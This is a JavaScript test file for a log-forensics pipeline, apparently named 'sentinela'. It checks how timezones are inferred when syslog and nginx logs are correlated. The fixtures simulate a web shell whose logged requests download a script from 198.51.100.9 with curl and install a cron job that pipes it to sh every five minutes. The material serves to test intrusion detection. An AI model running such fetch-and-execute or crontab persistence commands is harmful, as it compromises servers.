import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

/**
 * Fuso entre arquivos do mesmo envio: o auth.log classico ("Nov 25 10:05:00",
 * sem fuso) e o access.log do nginx ("[25/Nov/2026:10:02:00 -0300]") saem do
 * mesmo relogio. Lido como UTC, o cron que o web shell criou aparecia tres horas
 * ANTES do proprio web shell. Com fuso discordando, ou sem referencia, nada e
 * deduzido e a lacuna diz por que.
 */
const an = await import('../src/pipeline/analysis.js');
const { inferNaiveOffset, openSource, createLineParser, formatOffset } = await import('../src/pipeline/generic.js');

async function withFiles(files, fn) {
  const dir = await mkdtemp(join(tmpdir(), 'sentinela-fuso-'));
  const paths = [];
  for (const [name, lines] of Object.entries(files)) {
    const p = join(dir, name);
    await writeFile(p, lines.join('\n'));
    paths.push(p);
  }
  try {
    return await fn(paths);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
}

async function analyze(files) {
  return withFiles(files, async (paths) => {
    const a = an.create({ name: 'envio', origin: 'upload' });
    for (const p of paths) await an.addServerFile(a, p, { owned: false });
    await an.run(a);
    assert.equal(a.status, 'ready', a.error);
    const o = an.overview(a);
    const gaps = a.context.gaps;
    await an.remove(a.id);
    return { o, gaps };
  });
}

const W = (t, req, st, bytes, off = '-0300') => `203.0.113.88 - - [25/Nov/2026:${t} ${off}] "${req} HTTP/1.1" ${st} ${bytes} "-" "Mozilla/5.0"`;
const SITE = Array.from({ length: 6 }, (_, i) => `198.51.100.43 - - [25/Nov/2026:09:5${i}:00 -0300] "GET / HTTP/1.1" 200 15230 "-" "Mozilla/5.0"`);
const ACCESS = [
  ...SITE,
  W('09:58:00', 'POST /protocolo/anexos', 201, 87),
  W('10:00:00', 'GET /uploads/protocolo/doc_44.php?c=id', 200, 54),
  W('10:01:00', 'GET /uploads/protocolo/doc_44.php?c=curl%20-s%20http://198.51.100.9/u.sh%20-o%20/tmp/u.sh', 200, 12),
  W('10:02:00', 'GET /uploads/protocolo/doc_44.php?c=(crontab%20-l;echo%20%22*/5%20*%20*%20*%20*%20curl%20-s%20http://198.51.100.9/u.sh|sh%22)|crontab%20-', 200, 0),
];
const AUTH = [
  'Nov 25 09:30:00 srv-pref sshd[6001]: Accepted publickey for admin from 10.0.0.5 port 50110 ssh2',
  'Nov 25 10:05:00 srv-pref CRON[7001]: (www-data) CMD (curl -s http://198.51.100.9/u.sh | sh)',
  'Nov 25 10:10:00 srv-pref CRON[7002]: (www-data) CMD (curl -s http://198.51.100.9/u.sh | sh)',
];

test('auth.log sem fuso + access.log em -0300: o cron do web shell vem DEPOIS do agendamento que o criou', async () => {
  await withFiles({ 'auth.log': AUTH, 'access.log': ACCESS }, async (paths) => {
    const zone = await inferNaiveOffset(paths);
    assert.equal(zone.offsetMs, -3 * 3600_000);
    assert.deepEqual(zone.tz, { offset: '-03:00', from: ['access.log'] });
    const { batches, stats } = await openSource(paths[0], { naiveOffsetMs: zone.offsetMs });
    const evs = [];
    for await (const b of batches) evs.push(...b);
    assert.equal(evs[1].ts, '2026-11-25T13:05:00.000Z');
    assert.equal(stats.tz_assumed, 3);
  });
  const { o, gaps } = await analyze({ 'auth.log': AUTH, 'access.log': ACCESS });
  assert.equal(o.cases.length, 1);
  const c = o.cases[0];
  assert.ok(c.stages.includes('persistencia'));
  // o caso comeca no envio pelo site, nao no cron
  assert.equal(c.opened_at, '2026-11-25T12:58:00.000Z');
  assert.ok(gaps.some((g) => /3 registros sem fuso explicito foram lidos no fuso -03:00, o mesmo de access\.log/.test(g)), gaps.join(' | '));
  assert.ok(!gaps.some((g) => /tratados como UTC/.test(g)), gaps.join(' | '));
});

test('arquivos com fuso discordando (-0300 e +01:00): a linha sem fuso fica em UTC e a lacuna diz por que', async () => {
  const app = ['2026-11-25T11:00:00+01:00 app[1]: INFO pedido 1', '2026-11-25T11:00:05+01:00 app[1]: INFO pedido 2'];
  await withFiles({ 'auth.log': AUTH, 'access.log': ACCESS, 'app.log': app }, async (paths) => {
    const zone = await inferNaiveOffset(paths);
    assert.equal(zone.offsetMs, 0);
    assert.deepEqual(zone.tz, { conflict: ['-03:00', '+01:00'] });
  });
  const { gaps } = await analyze({ 'auth.log': AUTH, 'access.log': ACCESS, 'app.log': app });
  assert.ok(gaps.some((g) => /3 registros sem fuso explicito foram tratados como UTC: os arquivos com fuso discordam \(-03:00 e \+01:00\)/.test(g)), gaps.join(' | '));
});

test('sem referencia (so syslog classico), "Z" de aplicacao ou offset zero: nada e deduzido', async () => {
  const z = ['2026-11-25T13:00:00.000Z app[1]: INFO pedido 1'];
  const zero = ACCESS.map((l) => l.replace('-0300', '+0000'));
  await withFiles({ 'auth.log': AUTH }, async (paths) => assert.deepEqual(await inferNaiveOffset(paths), { offsetMs: 0, tz: null }));
  await withFiles({ 'auth.log': AUTH, 'app.log': z }, async (paths) => assert.deepEqual(await inferNaiveOffset(paths), { offsetMs: 0, tz: null }));
  await withFiles({ 'auth.log': AUTH, 'access.log': zero }, async (paths) => assert.deepEqual(await inferNaiveOffset(paths), { offsetMs: 0, tz: null }));
  // todos com fuso: nada a deduzir, nada muda
  await withFiles({ 'access.log': ACCESS }, async (paths) => assert.deepEqual(await inferNaiveOffset(paths), { offsetMs: 0, tz: null }));
  const { gaps } = await analyze({ 'auth.log': AUTH });
  assert.ok(gaps.some((g) => /^3 registros sem fuso explicito foram tratados como UTC\.$/.test(g)), gaps.join(' | '));
});

test('um arquivo colado com as duas coisas (syslog sem fuso e access log em -0300) tambem usa o fuso do access log', async () => {
  await withFiles({ 'colado.log': [...AUTH, ...ACCESS] }, async (paths) => {
    const zone = await inferNaiveOffset(paths);
    assert.equal(zone.tz?.offset, '-03:00');
  });
});

test('modo vigia: linha sem fuso no fuso da maquina; linha com fuso nao muda', () => {
  const parse = createLineParser('auth.log', { naiveOffset: () => -3 * 3600_000 });
  assert.equal(parse('Nov 25 10:05:00 srv-pref CRON[7001]: (www-data) CMD (true)').ts, '2026-11-25T13:05:00.000Z');
  assert.equal(parse('2026-11-25T10:05:00-03:00 srv-pref CRON[7001]: (www-data) CMD (true)').ts, '2026-11-25T13:05:00.000Z');
  assert.deepEqual(parse.counts, { with_tz: 1, tz_assumed: 1 });
  // sem fuso informado: UTC, como antes
  assert.equal(createLineParser('auth.log')('Nov 25 10:05:00 srv-pref CRON[7001]: (www-data) CMD (true)').ts, '2026-11-25T10:05:00.000Z');
  assert.equal(formatOffset(-3 * 3600_000), '-03:00');
  assert.equal(formatOffset(5.5 * 3600_000), '+05:30');
});
